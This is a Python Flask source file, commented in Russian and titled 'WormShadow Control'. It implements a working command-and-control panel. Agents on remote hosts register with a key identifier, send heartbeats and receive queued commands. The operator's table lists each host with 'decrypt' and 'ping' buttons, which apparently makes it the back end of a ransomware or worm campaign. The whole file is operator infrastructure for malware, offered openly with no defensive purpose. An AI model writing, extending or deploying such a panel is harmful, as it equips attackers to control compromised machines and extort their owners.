# panel.py — веб-панель управления (исправлено)

import json
import os
import secrets
import time
from functools import wraps
from pathlib import Path

from flask import Flask, request, jsonify, render_template_string

app = Flask(__name__)
ADMIN_TOKEN = os.environ.get("WS_TOKEN", secrets.token_urlsafe(24))
DB_PATH = Path(os.environ.get("WS_DB", "agents.json"))
SHARED_SECRET = os.environ.get("WS_SHARED_SECRET", "change-me")
AGENTS = {}

LOGIN_HTML = """
<!doctype html><html><head><title>WS Panel</title>
<style>body{font-family:monospace;background:#111;color:#0f0;padding:2em}</style>
</head><body>
<h1>WormShadow Control</h1>
<form method="post" action="/login">
  <input name="token" placeholder="admin token" autofocus>
  <button>enter</button>
</form>
</body></html>
"""

PANEL_HTML = """
<!doctype html><html><head><title>Panel</title>
<style>body{font-family:monospace;background:#111;color:#0f0;padding:2em}
table{border-collapse:collapse}td,th{border:1px solid #0f0;padding:8px}
button{background:#0f0;color:#111;border:0;padding:6px 12px;cursor:pointer}
.on{color:#0f0}.off{color:#f00}</style>
</head><body>
<h1>Agents</h1>
<table>
<tr><th>id</th><th>host</th><th>key_id</th><th>last_seen</th><th>status</th><th>action</th></tr>
{% for a in agents %}
<tr>
  <td>{{ a['id'] }}</td>
  <td>{{ a['host'] }}</td>
  <td>{{ a['key_id'] }}</td>
  <td>{{ a['last_seen'] }}</td>
  <td class="{{ 'on' if a['status']=='online' else 'off' }}">{{ a['status'] }}</td>
  <td>
    <button onclick="cmd('{{ a['id'] }}','decrypt')">decrypt</button>
    <button onclick="cmd('{{ a['id'] }}','ping')">ping</button>
  </td>
</tr>
{% endfor %}
</table>
<script>
const ADMIN_TOKEN = {{ token|tojson }};
function cmd(id, action){
  fetch('/api/cmd', {method:'POST',
    headers:{'Content-Type':'application/json','X-Token':ADMIN_TOKEN},
    body: JSON.stringify({agent_id:id, action:action})
  }).then(r=>r.json()).then(d=>alert(JSON.stringify(d)));
}
</script>
</body></html>
"""


def load_agents():
    global AGENTS
    if DB_PATH.exists():
        try:
            AGENTS = json.loads(DB_PATH.read_text(encoding="utf-8"))
        except Exception:
            AGENTS = {}
    else:
        AGENTS = {}


def save_agents():
    try:
        DB_PATH.write_text(
            json.dumps(AGENTS, indent=2), encoding="utf-8"
        )
    except Exception:
        pass


def mark_status():
    now = time.time()
    for a in AGENTS.values():
        last = a.get("last_seen_ts", 0)
        a["status"] = "online" if now - last < 180 else "offline"


def require_token(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        tok = request.headers.get("X-Token")
        if tok != ADMIN_TOKEN:
            return jsonify({"error": "unauthorized"}), 403
        return f(*args, **kwargs)
    return wrapper


def require_agent_secret(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        if request.headers.get("X-Agent-Secret") != SHARED_SECRET:
            return jsonify({"error": "forbidden"}), 403
        return f(*args, **kwargs)
    return wrapper


@app.route("/")
def index():
    return render_template_string(LOGIN_HTML)


@app.route("/login", methods=["POST"])
def login():
    if request.form.get("token") == ADMIN_TOKEN:
        mark_status()
        return render_template_string(
            PANEL_HTML, agents=list(AGENTS.values()), token=ADMIN_TOKEN
        )
    return "denied", 403


@app.route("/api/register", methods=["POST"])
@require_agent_secret
def register():
    data = request.get_json(force=True)
    aid = data["agent_id"]
    now = time.time()
    AGENTS[aid] = {
        "id": aid,
        "host": data.get("host", "?"),
        "key_id": data.get("key_id", "?"),
        "last_seen": int(now),
        "last_seen_ts": now,
        "status": "online",
        "pending_cmd": None,
    }
    save_agents()
    return jsonify({"ok": True})


@app.route("/api/heartbeat", methods=["POST"])
@require_agent_secret
def heartbeat():
    data = request.get_json(force=True)
    aid = data["agent_id"]
    if aid not in AGENTS:
        return jsonify({"ok": False}), 404
    now = time.time()
    AGENTS[aid]["last_seen"] = int(now)
    AGENTS[aid]["last_seen_ts"] = now
    AGENTS[aid]["status"] = "online"
    cmd = AGENTS[aid].get("pending_cmd")
    AGENTS[aid]["pending_cmd"] = None
    save_agents()
    return jsonify({"ok": True, "cmd": cmd})


@app.route("/api/cmd", methods=["POST"])
@require_token
def cmd():
    data = request.get_json(force=True)
    aid = data["agent_id"]
    if aid not in AGENTS:
        return jsonify({"error": "no such agent"}), 404
    AGENTS[aid]["pending_cmd"] = data["action"]
    save_agents()
    return jsonify({"ok": True, "queued": data["action"]})


def serve(host="0.0.0.0", port=8080):
    load_agents()
    print(f"[panel] token={ADMIN_TOKEN}")
    print(f"[panel] shared_secret={SHARED_SECRET}")
    try:
        from waitress import serve as w_serve
        w_serve(app, host=host, port=port, threads=8)
    except ImportError:
        print("[panel] waitress not installed, falling back to dev server")
        app.run(host=host, port=port, threaded=True)


if __name__ == "__main__":
    serve()
